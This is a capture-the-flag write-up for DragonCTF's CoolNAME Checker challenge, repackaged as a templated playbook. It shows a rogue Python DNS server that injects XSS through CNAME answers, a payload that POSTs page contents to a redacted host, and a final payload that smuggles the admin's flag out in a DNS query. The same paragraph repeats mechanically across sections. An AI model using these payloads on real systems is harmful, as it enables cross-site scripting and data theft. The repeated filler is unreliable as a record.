# CoolNAME Checker [324 points] (19 solves)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7D2B9366B9145BB7`
> Repository: p4-team/ctf
> Original path: 2020-11-20-dragonctf/coolname_checker/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2020-11-20-dragonctf/coolname_checker/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2020 11 20 Dragonctf
**Difficulty:** 

## Description

The website allows us to enter an IP and the server will make a DNS request to it (judging from the name it's going to be a CNAME DNS query). Below is a quick nonce solver we used, which was executed with a simple JS script in console. The button *show to admin* hinted at an XSS vuln. We ran a simple python DNS server from here. This allowed us to return arbitrary responses quite easily.

## Concept

The website allows us to enter an IP and the server will make a DNS request to it (judging from the name it's going to be a CNAME DNS query). Below is a quick nonce solver we used, which was executed with a simple JS script in console. The button *show to admin* hinted at an XSS vuln. We ran a simple python DNS server from here. This allowed us to return arbitrary responses quite easily.

## Objective

Reproduce the documented solution for CoolNAME Checker [324 points] (19 solves) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Part 0: research
- Part 0: research (command 2)
- Part 1: solution

## Tools

python

## Phases

### analysis: Part 0: research

The website allows us to enter an IP and the server will make a DNS request to it (judging from the name it's going to be a CNAME DNS query). Below is a quick nonce solver we used, which was executed with a simple JS script in console. The button *show to admin* hinted at an XSS vuln. We ran a simple python DNS server from here. This allowed us to return arbitrary responses quite easily.

```js
const nonce = document.querySelector('input[name="nonce"]').value;
fetch('https://%REDACTED%', { method: 'POST', body: nonce })
    .then(res => res.text())
    .then(res => document.querySelector('input[name="pow"]').value = res);
document.querySelector('input[name="srv"]').value = "%REDACTED%";
```

**Expected:** show to admin* hinted at an XSS vuln.

### analysis: Part 0: research (command 2)

The website allows us to enter an IP and the server will make a DNS request to it (judging from the name it's going to be a CNAME DNS query). Below is a quick nonce solver we used, which was executed with a simple JS script in console. The button *show to admin* hinted at an XSS vuln. We ran a simple python DNS server from here. This allowed us to return arbitrary responses quite easily.

```python
from time import sleep

from dnslib import RR
from dnslib.server import DNSServer

#PAYLOAD = 'fetch(\'%REDACTED\',{body:document.body.innerHTML,method:\'POST\'})'
#PAYLOAD = ''
PAYLOAD = ''

class Resolver:
    def resolve(self, request, handler):
        reply = request.reply()
        resname = str(request.q.qname)[:-1]
        reply.add_answer(*RR.fromZone(resname + ' 2137 CNAME ' + PAYLOAD))
        return reply

if __name__ == '__main__':
    resolver = Resolver()
    s = DNSServer(resolver, port=53, address='0.0.0.0', tcp=False)
    s.start_thread()

    try:
        while 1:
            sleep(0.1)
    except KeyboardInterrupt:
        pass
    finally:
        s.stop()
```

**Expected:** show to admin* hinted at an XSS vuln.

### exploitation: Part 1: solution

We quickly realised, that above payloads worked on local side - meaning that XSS was working, but we couldn't get admin to hit our requestbin. On top of that, payload couldn't contain spaces. It took us quite some time to read challenge carefully. *Only udp/53 outgoing traffic allowed from server*. That meant we needed to smuggle flag in a DNS query. Final payload: Flag: <REDACTED_FLAG>

Documented artifact:
window.location=('http://'+document.getElementById('flag').innerHTML.substr(14).split('').reduce((hex,c)=>hex+=c.charCodeAt(0).toString(16),'').substr(0,60)+'.%REDACTED%')

## Source

- Repository: `p4-team/ctf`
- Path: `2020-11-20-dragonctf/coolname_checker/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2020-11-20-dragonctf/coolname_checker/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
